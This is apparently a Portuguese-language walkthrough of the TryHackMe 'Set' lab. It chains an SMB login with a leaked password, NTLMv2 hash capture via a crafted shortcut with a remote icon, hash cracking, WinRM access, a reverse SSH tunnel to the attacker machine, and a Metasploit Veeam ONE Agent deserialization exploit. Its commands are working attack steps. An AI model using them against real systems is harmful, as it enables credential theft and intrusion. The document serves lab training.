# Set

[Abrir a sala no TryHackMe](https://tryhackme.com/room/set)

Esta sala combina enumeração de conteúdo web, acesso a um compartilhamento SMB, captura de autenticação NTLMv2 e execução de comandos no Veeam ONE Agent. Substitua `<IP>` pelo endereço da VM e `<VPN_IP>` pelo endereço da interface VPN da Kali local.

## Tarefa 1, pergunta 1 - Flag 1

Verifique os serviços e o site HTTPS. A página carrega uma relação de funcionários em XML; consulte o arquivo diretamente:

```bash
nmap -Pn -sT -p 80,443,445,5985,2805 <IP>
curl -sk --resolve set.windcorp.thm:443:<IP> \
  https://set.windcorp.thm/assets/data/users.xml
```

Entre as contas exibidas, teste `myrtleowe` com a senha indicada no XML no compartilhamento `Files`. Liste e leia os arquivos da pasta antes de avançar:

```bash
smbclient //<IP>/Files -U 'myrtleowe%<SENHA_MYRTLE>' -c 'ls; get Info.txt /tmp/set-info.txt'
cat /tmp/set-info.txt
```

O conteúdo de `Info.txt` fornece a primeira flag e indica que o compartilhamento aceita gravação.

Resposta: `THM{4c6...}`

## Tarefa 1, pergunta 2 - Flag 2

Crie um atalho Windows com um ícone remoto que aponte para sua máquina. Quando um usuário abrir a pasta que contém o atalho, o Windows tentará buscar o ícone via SMB e enviará uma autenticação NTLMv2. O IP da URL UNC precisa ser alcançável a partir da VM.

```bash
python3 - <<'PY'
import pylnk3

slash = chr(92)
target = slash.join(['C:', 'Windows', 'System32', 'notepad.exe'])
icon = slash * 2 + slash.join(['<VPN_IP>', 'share', 'icon.ico'])
pylnk3.for_file(target, lnk_name='set-review.lnk', icon_file=icon)
PY
echo 'Arquivos para revisão' > set-notes.txt
zip -q set-review.zip set-review.lnk set-notes.txt
sudo responder -I tun0
```

Em outro terminal, envie o ZIP ao compartilhamento:

```bash
smbclient //<IP>/Files -U 'myrtleowe%<SENHA_MYRTLE>' \
  -c 'put set-review.zip set-review.zip'
```

O Responder deve registrar uma tentativa de `MichelleWat`. Passe a linha capturada ao John no formato NetNTLMv2 e valide a senha descoberta pelo WinRM:

```bash
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt michelle.hash
evil-winrm -i <IP> -u MichelleWat -p '<SENHA_DESCOBERTA>'
```

No desktop de MichelleWat, leia `Flag2.txt`:

```powershell
Get-Content C:\Users\MichelleWat\Desktop\Flag2.txt
```

O conteúdo de `Flag2.txt` resolve a segunda pergunta.

Resposta: `THM{690...}`

## Tarefa 1, pergunta 3 - Flag 3

A porta 2805 do agente está acessível pela própria VM, mas pode não responder diretamente pela VPN. Encaminhe-a por um túnel SSH reverso. Gere uma chave temporária na Kali, autorize a chave pública para o usuário Kali e transfira a privada para a sessão WinRM de MichelleWat. O comando abaixo usa o cliente OpenSSH do Windows; ajuste os caminhos conforme sua instância.

```bash
ssh-keygen -t ed25519 -N '' -f /tmp/set_tunnel
cat /tmp/set_tunnel.pub >> ~/.ssh/authorized_keys
python3 -m http.server 8000 --bind <VPN_IP> --directory /tmp
```

```powershell
Invoke-WebRequest http://<VPN_IP>:8000/set_tunnel -OutFile C:\Users\MichelleWat\set_tunnel
icacls C:\Users\MichelleWat\set_tunnel /inheritance:r
icacls C:\Users\MichelleWat\set_tunnel /grant:r MichelleWat:R
Start-Process ssh.exe -ArgumentList '-o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -i C:\Users\MichelleWat\set_tunnel -N -R 2805:127.0.0.1:2805 kali@<VPN_IP>' -WindowStyle Hidden -PassThru
```

Confirme na Kali que `127.0.0.1:2805` aceita conexões. No Metasploit, use o módulo de desserialização do Veeam ONE Agent. Um comando simples, como `whoami` redirecionado para um arquivo no desktop de MichelleWat, permite confirmar a execução como `set\one` antes de procurar a flag final.

```text
use exploit/windows/misc/veeam_one_agent_deserialization
set RHOSTS 127.0.0.1
set target 0
set PAYLOAD cmd/windows/generic
set DisablePayloadHandler true
set CMD cmd.exe /c whoami > C:/Users/MichelleWat/Desktop/set-proof.txt
exploit
```

```powershell
Get-Content C:\Users\MichelleWat\Desktop\set-proof.txt
```

Depois de confirmar o contexto privilegiado, execute novamente o módulo com um comando que copie ou leia `C:\Users\Administrator\Desktop\Flag3.txt` para um caminho legível por MichelleWat. A execução desse serviço pode interromper a sessão; se a porta 2805 deixar de responder, restabeleça o túnel e aguarde o agente reiniciar antes da próxima tentativa.

```text
set CMD cmd.exe /c type C:/Users/Administrator/Desktop/Flag3.txt > C:/Users/MichelleWat/Desktop/set-flag3.txt
exploit
```

Na sessão WinRM, leia `C:\Users\MichelleWat\Desktop\set-flag3.txt` para obter a terceira resposta.

Resposta: `THM{934...}`

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
